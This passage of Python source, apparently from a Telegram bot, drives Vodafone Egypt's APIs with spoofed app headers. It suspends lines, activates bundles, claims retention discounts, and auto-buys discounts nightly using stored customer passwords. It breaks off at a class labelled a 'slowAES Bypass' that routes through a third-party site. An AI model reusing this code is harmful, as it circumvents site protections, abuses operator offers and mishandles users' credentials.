    """طلب إيقاف الخط (يحتاج الرقم القومي)."""
    try:
        token, _ = await login_vodafone(phone, password, "main")
    except Exception as exc:  # noqa: BLE001
        return {"success": False, "message": str(exc)}

    url = f"{VODAFONE_API}/pom/productOrder"
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": phone,
            "api-host": "ProductOrderingManagement",
            "useCase": "Suspension",
            "api-version": "v2",
        },
        fingerprint_msisdn=phone,
    )
    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [
            {
                "action": "insert",
                "product": {
                    "id": "LineSuspension",
                    "characteristic": [
                        {"name": "NationalID", "value": national_id},
                        {"name": "SuspensionReason", "value": "CustomerRequest"},
                    ],
                    "relatedParty": [{"id": phone, "name": "MSISDN", "role": "Subscriber"}],
                },
                "eCode": 0,
            }
        ],
        "@type": "Suspension",
    }
    status, data, raw = await async_request("POST", url, headers=headers, json_body=payload, timeout=30)
    if status in (200, 201, 202):
        return {"success": True, "message": "✅ تم إرسال طلب إيقاف الخط. هيتنفذ خلال دقائق."}
    reason = ""
    if isinstance(data, dict):
        reason = str(data.get("message") or data.get("reason") or data.get("code") or "")
    return {"success": False, "message": f"❌ فشل إيقاف الخط (كود {status}) {reason[:150]}"}


# ==============================================================================
#  4.11  التقرير الشامل للخط
# ==============================================================================
async def get_full_report(token: str, phone: str) -> Dict[str, Any]:
    """تقرير شامل: بيانات الخط + الرصيد + الباقة + الصلاحية + النقاط + الاشتراكات + المستحق."""
    dash, bal, subs, due = await asyncio.gather(
        get_dashboard_data(token, phone),
        get_balance_flex(token, phone),
        get_subscriptions(token, phone),
        get_due_balance(token, phone),
        return_exceptions=True,
    )
    dash_dict = dash if isinstance(dash, dict) else {}
    report: Dict[str, Any] = {
        "phone": phone,
        "name": dash_dict.get("name") or extract_name_from_jwt(token, ""),
        "customer_id": dash_dict.get("customer_id") or "—",
        "system": dash_dict.get("system") or translate_system(extract_tariff_from_jwt(token)),
        "balance": dash_dict.get("balance"),
        "flex": dash_dict.get("flex"),
        "total_flex": dash_dict.get("total_flex"),
        "renewal": dash_dict.get("renewal") or "غير متاح",
        "days_left": dash_dict.get("days_left"),
        "loyalty_points": dash_dict.get("loyalty_points"),
        "loyalty_egp": dash_dict.get("loyalty_egp"),
        "due": None,
        "subscriptions": [],
        "buckets": [],
    }
    if isinstance(bal, dict) and bal.get("success"):
        if report["balance"] is None:
            report["balance"] = bal.get("balance")
        if report["flex"] is None:
            report["flex"] = bal.get("flex_remaining")
        report["buckets"] = bal.get("buckets", [])
    if isinstance(subs, tuple) and subs[0]:
        report["subscriptions"] = parse_subscriptions(subs[1])
    if isinstance(due, dict) and due.get("success"):
        report["due"] = due.get("due")
    elif isinstance(dash_dict.get("negative_balance"), (int, float)) and dash_dict["negative_balance"] < 0:
        report["due"] = abs(float(dash_dict["negative_balance"]))
    return report


# ==============================================================================
#  القسم 4 (ب) : خدمات الباقات والعروض
# ==============================================================================

EPO_URL = f"{VODAFONE_API}/epo/eligibleProductOffering"
PRODUCT_ORDER_URL = f"{VODAFONE_API}/pom/productOrder"

# نسخ بوابة الويب — ريكويستات باقات الإنترنت المُحدّثة (clientId: WebsiteConsumer)
EPO_URL_WEB = f"{VODAFONE_WEB}/epo/eligibleProductOffering"
PRODUCT_ORDER_URL_WEB = f"{VODAFONE_WEB}/pom/productOrder"
MI_PROFILE_URL_WEB = f"{VODAFONE_WEB}/pim/product"
MI_MANAGEMENT_REFERER = "https://web.vodafone.com.eg/spa/miManagement"


# ==============================================================================
#  4.12  تفعيل باقات فليكس (2021 / 2024)
# ==============================================================================
def get_flex_bundle_id(price: int, system: str = "2024") -> Optional[str]:
    """يرجّع معرّف الباقة حسب السعر والنظام."""
    pair = FLEX_BUNDLES.get(int(price))
    if not pair:
        return None
    return pair[0] if system == "2021" else pair[1]


def _get_price_from_bundle_id(bundle_id: str) -> int:
    """استخراج سعر الباقة من معرّف الباقة."""
    for price, pair in FLEX_BUNDLES.items():
        if bundle_id in pair:
            return int(price)
    return 0


async def activate_flex_bundle(phone: str, token: str, bundle_id: str) -> Tuple[bool, str]:
    """تفعيل باقة فليكس.
    نظام 2021: عبر ريكوست الموبايل الحالي (FlexACPRenewal).
    نظام 2024: عبر ريكوست الويب الجديد (Tariff -> pom/productOrder على web.vodafone.com.eg).
    """
    # نظام 2024 يستخدم ريكوست الويب المحدث
    if bundle_id.startswith("Flex_2024_"):
        return await _activate_flex_2024_web(phone, token, bundle_id)

    # نظام 2021 يحتفظ بالكود السابق عبر جلسة الموبايل
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": phone,
            "api-host": "ProductOrderingManagement",
            "useCase": "FlexACPRenewal",
            "api-version": "v2",
            "X-Request-ID": f"FLEX_{int(now_cairo().timestamp())}",
        },
        fingerprint_msisdn=phone,
    )
    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [
            {
                "action": "insert",
                "id": bundle_id,
                "product": {
                    "characteristic": [
                        {"name": "PaymentMethod", "value": "ACP"},
                        {"name": "ACP", "value": "True"},
                        {"name": "SMSID", "value": "MUTE_SMS"},
                        {"name": "LangId", "value": "en"},
                        {"name": "ExecutionType", "value": "Sync"},
                    ],
                    "id": bundle_id,
                    "relatedParty": [{"id": phone, "name": "MSISDN", "role": "Subscriber"}],
                },
                "eCode": 0,
            }
        ],
        "@type": "FlexACPRenewal",
    }
    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL, headers=headers, json_body=payload, timeout=35
    )
    code = ""
    if isinstance(data, dict):
        code = str(data.get("code") or "")
    if status in (200, 201, 202) or code in ("3999", "1008"):
        return True, f"✅ تم تفعيل باقة فليكس ({bundle_id}) بنجاح 🎉"
    reason = ""
    if isinstance(data, dict):
        reason = str(data.get("reason") or data.get("message") or "")
    return False, f"❌ فشل تفعيل الباقة (كود {status}) {reason[:150]}"


async def _get_flex_2024_eligible_offers(token: str, phone: str) -> List[Dict[str, Any]]:
    """جلب عروض فليكس 2024 المؤهلة للخط من eligibleProductOffering."""
    url = f"{VODAFONE_WEB}/epo/eligibleProductOffering"
    params = {
        "type": "Tarrifs",
        "parts.customerAccount.type": "Consumer",
        "customerAccountId": phone,
    }
    headers = build_web_headers(
        phone, token, lang="EN",
        referer="https://web.vodafone.com.eg/spa/flexHome",
        extra=WEB_MIGRATION_EXTRA_HEADERS,
    )
    status, data, raw = await async_request(
        "GET", url, headers=headers, params=params, timeout=30
    )
    if status != 200 or not isinstance(data, list):
        return []
    return data


def _extract_enc_id_from_eligible(offers: List[Dict[str, Any]], bundle_id: str) -> Optional[str]:
    """استخراج encProductId لباقة معينة من رد eligibleProductOffering."""
    for group in offers:
        if not isinstance(group, dict):
            continue
        parts = group.get("parts") if isinstance(group.get("parts"), dict) else {}
        for offering in parts.get("productOffering") or []:
            if not isinstance(offering, dict):
                continue
            ids = offering.get("id") or []
            for id_item in ids:
                if isinstance(id_item, dict) and id_item.get("schemeID") == "ProductID":
                    if str(id_item.get("value")) == bundle_id:
                        # ابحث عن encProductId في نفس القائمة
                        for id_item2 in ids:
                            if isinstance(id_item2, dict) and id_item2.get("schemeName") == "EncProductID":
                                return str(id_item2.get("value") or "")
    return None


async def _activate_flex_2024_web(phone: str, token: str, bundle_id: str) -> Tuple[bool, str]:
    """تفعيل باقة فليكس 2024 عبر ريكوست الويب الجديد (Tariff -> pom/productOrder)."""
    tariff_info = FLEX_2024_TARIFF_INFO.get(bundle_id, {})
    rank = tariff_info.get("rank", "5")
    tariff_id = tariff_info.get("tariff_id", bundle_id.split("_")[-1])
    quota = tariff_info.get("quota", "0")
    price = _get_price_from_bundle_id(bundle_id)

    # استخراج CurrentTariffID من التوكن إن وجد (للrelatedParty)
    jwt_info = extract_jwt_userinfo(token)
    current_tariff_id = jwt_info.get("service_class_code") or "470"

    # --- الخطوة 1: جلب العروض المؤهلة والتحقق من أهلية الباقة ---
    eligible_offers = await _get_flex_2024_eligible_offers(token, phone)
    dynamic_enc_id = _extract_enc_id_from_eligible(eligible_offers, bundle_id)
    enc_product_id = dynamic_enc_id or FLEX_2024_ENC_PRODUCT_IDS.get(bundle_id, "")

    if not enc_product_id:
        return False, "❌ لم يتم العثور على معرّف المنتج المشفر لهذه الباقة."

    # --- الخطوة 2: إرسال طلب التحويل ---
    headers = build_web_headers(
        phone, token, lang="EN",
        referer="https://web.vodafone.com.eg/spa/migration",
        extra=WEB_MIGRATION_EXTRA_HEADERS,
    )

    payload = {
        "@type": "Tariff",
        "channel": {"name": "WEBSITE"},
        "orderItem": [
            {
                "id": bundle_id,
                "action": "add",
                "product": {
                    "encProductId": enc_product_id,
                    "relatedParty": [
                        {
                            "@referredType": "prepaid",
                            "name": "MSISDN",
                            "id": phone,
                            "role": "Subscriber",
                        },
                        {
                            "@referredType": "prepaid",
                            "id": str(current_tariff_id),
                            "name": "TariffID",
                            "role": "TariffID",
                        },
                    ],
                    "characteristic": [
                        {"name": "TariffRank", "value": rank},
                        {"name": "TariffID", "value": tariff_id},
                        {"name": "Quota", "value": quota},
                        {"name": "InterventionFlag", "value": "0"},
                    ],
                    "productSpecification": [
                        {"id": "Flex Family", "name": "BundleType"},
                        {"id": "ConsumerType", "name": "0"},
                        {"id": "0", "name": "RatePlanType"},
                    ],
                },
                "itemPrice": [
                    {
                        "name": "OriginalPrice",
                        "price": {"taxIncludedAmount": {"value": str(price), "unit": "LE"}},
                    }
                ],
            }
        ],
        "characteristic": [
            {"name": "MPTrackingID", "value": str(int(now_cairo().timestamp()))},
            {"name": "TopTariffs", "value": "5"},
        ],
    }

    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL_WEB, headers=headers, json_body=payload, timeout=35
    )

    if status in (200, 201, 202):
        logger.info(f"[FLEX_2024_ACTIVATE] Success for {mask_phone(phone)} bundle={bundle_id} status={status}")
        return True, f"✅ تم تفعيل باقة فليكس 2024 ({bundle_id}) بنجاح 🎉"

    reason = ""
    code = ""
    if isinstance(data, dict):
        reason = str(data.get("reason") or data.get("message") or "")
        code = str(data.get("code") or "")
    if code in ("1008", "3999") or "success with grace" in reason.lower():
        logger.info(f"[FLEX_2024_ACTIVATE] Grace success for {mask_phone(phone)} bundle={bundle_id} code={code}")
        return True, f"✅ تم تفعيل باقة فليكس 2024 ({bundle_id}) بنجاح (Grace) 🎉"

    # معالجة مخصصة لخطأ 403 / Action Not Permitted (كود 2001)
    if status == 403 or code == "2001" or "not permitted" in reason.lower():
        logger.warning(f"[FLEX_2024_ACTIVATE] Not permitted for {mask_phone(phone)} bundle={bundle_id}: {reason}")
        return False, f"❌ غير مسموح بتنفيذ هذه العملية على خطك (كود {code}). قد تحتاج لتغيير نظام الخط أولاً أو التواصل مع فودافون."

    logger.warning(f"[FLEX_2024_ACTIVATE] Failed for {mask_phone(phone)} bundle={bundle_id} status={status} code={code} reason={reason[:200]}")
    return False, f"❌ فشل تفعيل الباقة 2024 (كود {status}) {reason[:150]}"


# ==============================================================================
#  4.13  خصم راوتر VF DSL (بدون إضافة زر جديد — يستبدل الزر القديم)
# ==============================================================================
DSL_PROMO_URL = "https://mobile.vodafone.com.eg/services/dxl/promo/promotion"


def _dsl_discount_name(discount: Dict[str, Any]) -> str:
    """اسم عرض DSL من فودافون، بنفس فكرة extract_discount_description المرفقة."""
    for ch in discount.get("characteristics") or []:
        if not isinstance(ch, dict):
            continue
        name = str(ch.get("name") or "")
        value = str(ch.get("value") or "").strip()
        if name in ("ShortScript_Assignment", "Name_Assignment", "name") and value:
            cleaned = value.replace("استمتع", "").replace("بخصم", "").replace("لمدة", "").replace("شهر", "").strip()
            if cleaned:
                return cleaned
    return str(discount.get("name") or discount.get("id") or "عرض مميز").strip()


async def get_available_dsl_discounts(
    token: str,
    msisdn: str,
    landline_number: str,
) -> Tuple[List[Dict[str, Any]], str]:
    """GET /promo/promotion + DSLChangePlanRetention + landline. بدون باسورد."""
    params = {
        "@type": "Promo",
        "$.characteristics[@name=landline].value": landline_number,
        "$.context.type": "DSLChangePlanRetention",
    }
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": msisdn,
            "channel": "MOBILE",
            "useCase": "Promo",
            "api-version": "v2",
        },
        fingerprint_msisdn=msisdn,
    )
    status, data, raw = await async_request("GET", DSL_PROMO_URL, params=params, headers=headers, timeout=30)
    if status == 404:
        return [], "لا توجد عروض متاحة لهذا الرقم"
    if status != 200:
        if isinstance(data, dict) and str(data.get("code") or "") == "2001":
            return [], "لا توجد عروض متاحة حالياً"
        return [], f"فشل جلب عروض الراوتر (كود {status})"
    if isinstance(data, list) and data:
        return data, ""
    if isinstance(data, dict) and str(data.get("code") or "") == "2001":
        return [], "لا توجد عروض متاحة حالياً"
    return [], "لا توجد عروض متاحة لهذا الرقم"


async def activate_dsl_discount(
    token: str,
    msisdn: str,
    landline_number: str,
    promo_id: str,
) -> Tuple[Dict[str, Any], str]:
    """PATCH /promo/promotion/{promo_id} + DSLChangePlanRetention. بدون باسورد."""
    payload = {
        "channel": {"id": "5"},
        "context": {"type": "DSLChangePlanRetention"},
        "pattern": [
            {
                "characteristics": [
                    {"name": "landline", "value": landline_number}
                ]
            }
        ],
        "@type": "Promo",
    }
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": msisdn,
            "channel": "MOBILE",
            "useCase": "Promo",
            "api-version": "v2",
            "Content-Type": "application/json; charset=UTF-8",
        },
        fingerprint_msisdn=msisdn,
    )
    status, data, raw = await async_request(
        "PATCH", f"{DSL_PROMO_URL}/{promo_id}", headers=headers, json_body=payload, timeout=30
    )
    result = data if isinstance(data, dict) else {}
    if status == 500:
        return {}, "العرض غير متاح حالياً أو تم تفعيله مسبقاً"
    if status == 404:
        return {}, "العرض غير موجود أو انتهت صلاحيته"
    if status not in (200, 201, 202):
        return {}, f"فشل التفعيل (كود {status})"
    if "pattern" in result:
        return result, "success"
    if str(result.get("code") or "") == "2001":
        return {}, "العرض غير متاح حالياً"
    return result, "تم التفعيل بنجاح"


async def action_dsl_discount(update: Update, user_id: int) -> None:
    """الزر المستبدل بدل `6 هدايا ORA`: خصم راوتر VF DSL."""
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    set_state(user_id, "dsl_discount_landline", back="sec_packages")
    await send_message(
        update,
        user_id,
        (
            "🌐 *خصم راوتر VF DSL*\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "📞 أرسل رقم الخط الأرضي المرتبط بالراوتر.\n"
            "مثال الشكل فقط، الرقم يكون رقم خطك الأرضي."
        ),
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def handle_dsl_discount_landline(update: Update, user_id: int, text: str) -> None:
    """استقبال رقم الخط الأرضي، ثم عرض العروض الحقيقية."""
    landline = re.sub(r"\D+", "", text.strip())
    if not landline:
        await send_message(update, user_id, "❌ رقم غير صالح. أرسل رقم الخط الأرضي.", InlineKeyboardMarkup([[cancel_button()]]))
        return
    clear_state(user_id)
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return

    await ensure_fresh_token(user_id)
    user = get_user(user_id) or user
    ok, error = await get_available_dsl_discounts(user["access_token"], user["phone"], landline)
    if error:
        await send_message(update, user_id, f"❌ {error}", InlineKeyboardMarkup([[back_button("sec_packages")]]))
        return

    ctx_set(user_id, "dsl_discounts", ok)
    ctx_set(user_id, "dsl_landline", landline)
    lines = [
        "🌐 *خصم راوتر VF DSL*",
        "━━━━━━━━━━━━━━━━━━",
        f"📞 خط أرضي: `{landline}`",
        f"📋 العروض المتاحة: *{len(ok)}*",
        "",
    ]
    rows = []
    for idx, discount in enumerate(ok):
        desc = _dsl_discount_name(discount)
        lines.append(f"{idx + 1} - {desc}")
        rows.append([InlineKeyboardButton(f"🎁 العرض {idx + 1}", callback_data=f"dsl_select:{idx}")])
    rows.append([back_button("sec_packages")])
    await send_message(update, user_id, "\n".join(lines), InlineKeyboardMarkup(rows))


async def action_dsl_select(update: Update, user_id: int, index: int) -> None:
    discounts = ctx_get(user_id, "dsl_discounts") or []
    if index < 0 or index >= len(discounts):
        await answer_callback(update, "غير متاح.", alert=True)
        return
    discount = discounts[index]
    desc = _dsl_discount_name(discount)
    promo_id = str(discount.get("id") or "")
    await send_message(
        update,
        user_id,
        (
            "⚡ *تأكيد تفعيل خصم الراوتر*\n"
            "━━━━━━━━━━━━━━━━━━\n"
            f"🎁 العرض: *{desc}*\n"
            f"🆔 المعرّف: `{promo_id}`\n"
            "هل تريد التفعيل؟"
        ),
        InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("✅ تفعيل", callback_data=f"dsl_activate_ok:{index}")],
                [InlineKeyboardButton("❌ إلغاء", callback_data="sec_packages")],
            ]
        ),
    )


@single_flight("dsl_activate")
async def action_dsl_activate(update: Update, user_id: int, index: int) -> None:
    discounts = ctx_get(user_id, "dsl_discounts") or []
    landline = ctx_get(user_id, "dsl_landline") or ""
    if index < 0 or index >= len(discounts):
        await answer_callback(update, "غير متاح.", alert=True)
        return
    discount = discounts[index]
    promo_id = str(discount.get("id") or "")
    if not promo_id or not landline:
        await answer_callback(update, "بيانات العرض ناقصة.", alert=True)
        return
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    await ensure_fresh_token(user_id)
    user = get_user(user_id) or user

    result, status = await activate_dsl_discount(
        user["access_token"],
        user["phone"],
        landline,
        promo_id,
    )
    if status == "success":
        msg = "✅ تم التفعيل بنجاح"
    elif "غير متاح" in status or "مسبقاً" in status:
        msg = f"⚠️ {status}"
    elif status and status != "success":
        msg = f"✅ {status}"
    else:
        msg = "❌ فشل التفعيل\nحاول لاحقاً"
    await send_message(update, user_id, msg, InlineKeyboardMarkup([[back_button("sec_packages")]]))


# ==============================================================================
#  4.14  تزويد يومين (Flex Rollover)
# ==============================================================================
ADD_TWO_DAYS_ENC_PRODUCT_ID = os.getenv(
    "ADD_TWO_DAYS_ENC_PRODUCT_ID",
    "8UaJf2TAFkQncd2YduZwRAbXrixRX0FbzsLM/WakGJhTeK0tEE5sc5f4a8TXyo9FYlvdb1bT75cEIo+D1y5rkWQUjSwKtd0EJRxzp9wIrbuKtupFTfAhNLcfTdjt7hDOMkiZSWlblb1Ne9CrZgq2/ptclZCRIlstBSrTme3YLhxCUzhbMrwOuYQoJaMg6uXx/FrIO9Dd3tgz2kTemb36IO5s7N0rSYVzyzPOoHJb5gGC69r3InrZ9JJql/vr5cS+BP33wKGpUNg9P207RLPthMUVyTZSrCnGQMQ+fXXMocCGTEwzOH/D7DRf2GCGg2OHZLL/DfL1cc0Sh6Yoc1hb",
)


def _add_two_days_message(status_code: int, result: Any) -> str:
    """تفسير رد فودافون لتزويد اليومين."""
    result = result if isinstance(result, dict) else {}
    state = str(result.get("state") or result.get("status") or "").strip().lower()
    code = str(result.get("code") or "").strip()
    reason = str(result.get("reason") or result.get("message") or "").strip()[:300]
    ok_http = 200 <= status_code < 300

    if ok_http and state == "completed":
        return "✅ تم تأكيد إضافة يومين لباقة فليكس بنجاح 🎉"
    if ok_http and any(w in state for w in ("fail", "reject", "error", "cancel")):
        return f"❌ فودافون رفضت الطلب.\nالسبب: {reason or state}"
    if ok_http and (status_code == 202 or state in {"pending", "inprogress", "in_progress", "accepted", "acknowledged"}):
        return "⏳ تم استلام الطلب لكن التنفيذ لم يتأكد بعد. راجع الباقة في التطبيق قبل الإعادة."
    if ok_http:
        return f"⚠️ الخادم قبل الطلب (HTTP {status_code}) لكن لم يؤكد الاكتمال."
    if code == "3999":
        return "⏳ فودافون قبلت الطلب وهو قيد التنفيذ. راجع اشتراكاتك للتأكيد."
    if code == "2037":
        return "⚠️ تم استخدام تزويد اليومين من قبل هذا الشهر."
    if status_code == 401 or code == "1001":
        return "🔒 الجلسة انتهت. سجّل الدخول تاني."
    if code == "1005":
        return "📵 رقم الهاتف غير صالح."
    if status_code == 403:
        return "⛔ الخدمة غير متاحة للحساب ده حالياً."
    return f"❌ لم يتم تزويد اليومين.\nكود: {status_code} {code}\n{reason or 'الطلب غير متاح حالياً'}"


async def add_two_days(token: str, phone: str) -> str:
    """تزويد باقة فليكس يومين."""
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": phone,
            "api-host": "ProductOrderingManagement",
            "useCase": "FlexACPRenewal",
            "api-version": "v2",
            "X-Request-ID": f"FLEX_{int(now_cairo().timestamp())}",
        },
        fingerprint_msisdn=phone,
    )
    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [
            {
                "action": "insert",
                "id": "FLEX_ROLLOVER",
                "product": {
                    "characteristic": [
                        {"name": "PaymentMethod", "value": "ACP"},
                        {"name": "ACP", "value": "True"},
                        {"name": "SMSID", "value": "MUTE_SMS"},
                        {"name": "LangId", "value": "en"},
                        {"name": "ExecutionType", "value": "Sync"},
                    ],
                    "encProductId": ADD_TWO_DAYS_ENC_PRODUCT_ID,
                    "id": "Flex_2021_523",
                    "relatedParty": [{"id": phone, "name": "MSISDN", "role": "Subscriber"}],
                },
                "eCode": 0,
            }
        ],
        "@type": "FlexACPRenewal",
    }
    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL, headers=headers, json_body=payload, timeout=35
    )
    
    # ========== DEBUG LOGGING ==========
    logger.info(f"[ADD_2DAYS_DEBUG] ┌─── REQUEST ───")
    logger.info(f"[ADD_2DAYS_DEBUG] │ URL: {PRODUCT_ORDER_URL}")
    logger.info(f"[ADD_2DAYS_DEBUG] │ Phone: {mask_phone(phone)}")
    logger.info(f"[ADD_2DAYS_DEBUG] ├─── RESPONSE ───")
    logger.info(f"[ADD_2DAYS_DEBUG] │ Status Code: {status}")
    logger.info(f"[ADD_2DAYS_DEBUG] │ Data Type: {type(data).__name__}")
    logger.info(f"[ADD_2DAYS_DEBUG] │ Data Content: {str(data)[:1000] if data else 'None'}")
    logger.info(f"[ADD_2DAYS_DEBUG] │ Raw Text (first 500 chars): {raw[:500] if raw else 'None'}")
    logger.info(f"[ADD_2DAYS_DEBUG] └─────────────")
    # ===================================
    
    if status not in (200, 201, 202):
        logger.warning(f"add_two_days failed ({status}) for {mask_phone(phone)}: {raw[:250]}")
    return _add_two_days_message(status, data)

# ==============================================================================
#  4.14  خصم فليكس (Intervention Tariff)
# ==============================================================================
async def login_for_flex_discount(phone: str, password: str) -> Optional[Dict[str, Any]]:
    """تسجيل دخول عميل الخصم واستخراج كود النظام الرقمي واسمه الحقيقي من التوكن."""
    try:
        token, _ = await login_vodafone(phone, password, "discount")
    except Exception as exc:  # noqa: BLE001
        logger.warning(f"login_for_flex_discount failed: {exc}")
        return None
    jwt_info = extract_jwt_userinfo(token)
    # فودافون في InterventionTariff بتحتاج الكود الرقمي (serviceClassCode) مش الاسم النصي
    numeric_tariff_id = jwt_info.get("service_class_code") or extract_tariff_from_jwt(token)
    return {
        "access_token": token,
        "phone_number": phone,
        "current_tariff_id": numeric_tariff_id,
        "current_plan_name": translate_system(extract_tariff_from_jwt(token)),
    }


async def get_flex_discount_offers(login_data: Dict[str, Any]) -> List[Dict[str, Any]]:
    """جلب عروض خصم فليكس المتاحة."""
    phone = login_data["phone_number"]
    token = _clean_bearer(login_data["access_token"])
    url = (
        f"{EPO_URL}?customerAccountId={phone}"
        f"&parts.customerAccount.type=Consumer&Accept-Language=ar&type=Tarrifs"
    )
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {token}",
            "msisdn": phone,
            "api-host": "EligibleProductOfferingHost",
            "useCase": "Tarrifs",
            "api-version": "v2",
        },
        fingerprint_msisdn=phone,
    )
    status, data, raw = await async_request("GET", url, headers=headers, timeout=30)
    if status != 200 or not isinstance(data, list):
        return []
    return extract_all_flex_discount_offers(data)


def extract_all_flex_discount_offers(offers_data: Any) -> List[Dict[str, Any]]:
    """استخراج عروض الخصم من رد eligibleProductOffering بأمان كامل."""
    if not offers_data or not isinstance(offers_data, list):
        return []
    offers: List[Dict[str, Any]] = []
    seen = set()

    for group in offers_data:
        if not isinstance(group, dict):
            continue
        parts = group.get("parts") if isinstance(group.get("parts"), dict) else {}
        for offering in parts.get("productOffering") or []:
            if not isinstance(offering, dict):
                continue
            for line_item in offering.get("lineItem") or []:
                if not isinstance(line_item, dict):
                    continue
                desc = str(line_item.get("desc") or "")
                if not any(w in desc for w in ("خليك", "خصم", "فليكس")):
                    continue
                if line_item.get("type") not in ("Access fees Discount", "Usage fees Discount"):
                    continue

                name = str(line_item.get("name") or "")
                price = None
                for p in line_item.get("price") or []:
                    if not isinstance(p, dict):
                        continue
                    if p.get("text") == "OfferPrice":
                        pv = p.get("priceValue") if isinstance(p.get("priceValue"), dict) else {}
                        dp = pv.get("discountPrice") if isinstance(pv.get("discountPrice"), dict) else {}
                        if dp.get("value") is not None:
                            price = f"{dp['value']} جنيه"
                        break

                key = f"{name}_{price}"
                if key in seen:
                    continue
                seen.add(key)

                info: Dict[str, Any] = {
                    "name": name,
                    "desc": desc,
                    "type": str(line_item.get("type") or ""),
                    "product_id": None,
                    "tariff_id": None,
                    "tariff_rank": None,
                    "offer_rank": None,
                    "cohort_id": None,
                    "price": price,
                }

                char_obj = line_item.get("characteristic") if isinstance(line_item.get("characteristic"), dict) else {}
                for c in char_obj.get("characteristicsValue") or []:
                    if not isinstance(c, dict):
                        continue
                    cname = c.get("characteristicName")
                    if cname == "TibcoID":
                        info["product_id"] = c.get("value")
                    elif cname == "TariffID":
                        info["tariff_id"] = c.get("value")
                    elif cname == "OfferRank":
                        info["offer_rank"] = c.get("value")
                    elif cname == "CohortId":
                        info["cohort_id"] = c.get("value")

                for cat in line_item.get("category") or []:
                    if isinstance(cat, dict) and cat.get("listHierarchyId") == "TariffRank":
                        info["tariff_rank"] = cat.get("value")
                        break

                info["clean_desc"] = desc.split("،")[0][:80] if desc else ""

                if info["product_id"] and info["tariff_id"]:
                    offers.append(info)

    return offers


async def purchase_flex_discount_offer(
    login_data: Dict[str, Any], offer: Dict[str, Any]
) -> Dict[str, Any]:
    """شراء عرض خصم فليكس."""
    required = ["product_id", "tariff_id", "tariff_rank", "offer_rank", "cohort_id"]
    missing = [f for f in required if not offer.get(f)]
    if missing:
        return {"success": False, "message": f"❌ بيانات العرض ناقصة: {missing}"}

    current_tariff_id = login_data.get("current_tariff_id")
    if not current_tariff_id:
        return {
            "success": False,
            "message": "❌ مش قادرين نحدد نظامك الحالي. جرّب تسجيل دخول تاني.",
        }

    phone = login_data["phone_number"]
    token = _clean_bearer(login_data["access_token"])
    price_value = "0.0"
    if offer.get("price"):
        m = re.search(r"(\d+\.?\d*)", str(offer["price"]))
        if m:
            price_value = m.group(1)

    headers = build_base_headers(
        {
            "Authorization": f"Bearer {token}",
            "msisdn": phone,
            "api-host": "ProductOrderingManagement",
            "useCase": "InterventionTariff",
            "api-version": "v2",
        },
        fingerprint_msisdn=phone,
    )
    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [
            {
                "action": "insert",
                "id": str(offer["product_id"]),
                "product": {
                    "id": str(offer["product_id"]),
                    "characteristic": [
                        {"name": "PaymentMethod", "value": "ACP"},
                        {"name": "ACP", "value": "True"},
                        {"name": "SMSID", "value": "MUTE_SMS"},
                        {"name": "LangId", "value": "en"},
                        {"name": "ExecutionType", "value": "Sync"},
                        {"name": "TariffID", "value": str(offer["tariff_id"])},
                        {"name": "TariffRank", "value": str(offer["tariff_rank"])},
                        {"name": "OfferRank", "value": str(offer["offer_rank"])},
                        {"name": "CohortId", "value": str(offer["cohort_id"])},
                        {"name": "CurrentTariffID", "value": str(current_tariff_id)},
                        {"name": "Price", "value": price_value},
                    ],
                    "relatedParty": [{"id": phone, "name": "MSISDN", "role": "Subscriber"}],
                },
                "eCode": 0,
            }
        ],
        "@type": "InterventionTariff",
    }
    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL, headers=headers, json_body=payload, timeout=35
    )
    code = ""
    reason = ""
    if isinstance(data, dict):
        code = str(data.get("code") or "")
        reason = str(data.get("reason") or data.get("message") or "")
    if code == "1008":
        return {
            "success": True,
            "message": "✅ تم تنفيذ الخصم! هيظهر بعد أول عملية شحن أو تجديد للباقة.",
        }
    if status in (200, 201, 202) and code not in ("3999",):
        return {"success": True, "message": "✅ تم إرسال طلب الخصم بنجاح 🎉"}
    if code == "3999":
        return {"success": False, "message": "⚠️ فودافون رفضت الطلب (3999). جرّب تاني بعد شوية."}
    return {"success": False, "message": f"❌ فشل تنفيذ الخصم (كود {status}) {reason[:150]}"}


# ==============================================================================
#  4.15  تثبيت الخصم (Fixed Discount) — للجدولة 00:05
# ==============================================================================
async def execute_fixed_discount(phone: str, password: str) -> Dict[str, Any]:
    """تنفيذ تثبيت الخصم لرقم (بيستخدمه الـ Scheduler الساعة 00:05)."""
    login_data = await login_for_flex_discount(phone, password)
    if not login_data:
        return {"success": False, "message": "فشل تسجيل الدخول"}

    offers = await get_flex_discount_offers(login_data)
    if not offers:
        return {"success": False, "message": "لا توجد عروض خصم متاحة للرقم"}

    def price_num(o: Dict[str, Any]) -> float:
        m = re.search(r"(\d+\.?\d*)", str(o.get("price") or ""))
        return float(m.group(1)) if m else 9999.0

    best = sorted(offers, key=price_num)[0]
    return await purchase_flex_discount_offer(login_data, best)


# ==============================================================================
#  4.16  تحويل النظام لـ 14 قرش (slowAES Bypass)
# ==============================================================================
class QirshMandatory14:
    """تحويل الخط لنظام 14 قرش عبر تجاوز حماية slowAES مع إغلاق آمن للجلسة."""

    BASE_URL = "https://meddo.great-site.net/WorryFreee.php"
    PARAMS = {"i": "3"}
    HEADERS = {
        "User-Agent": (
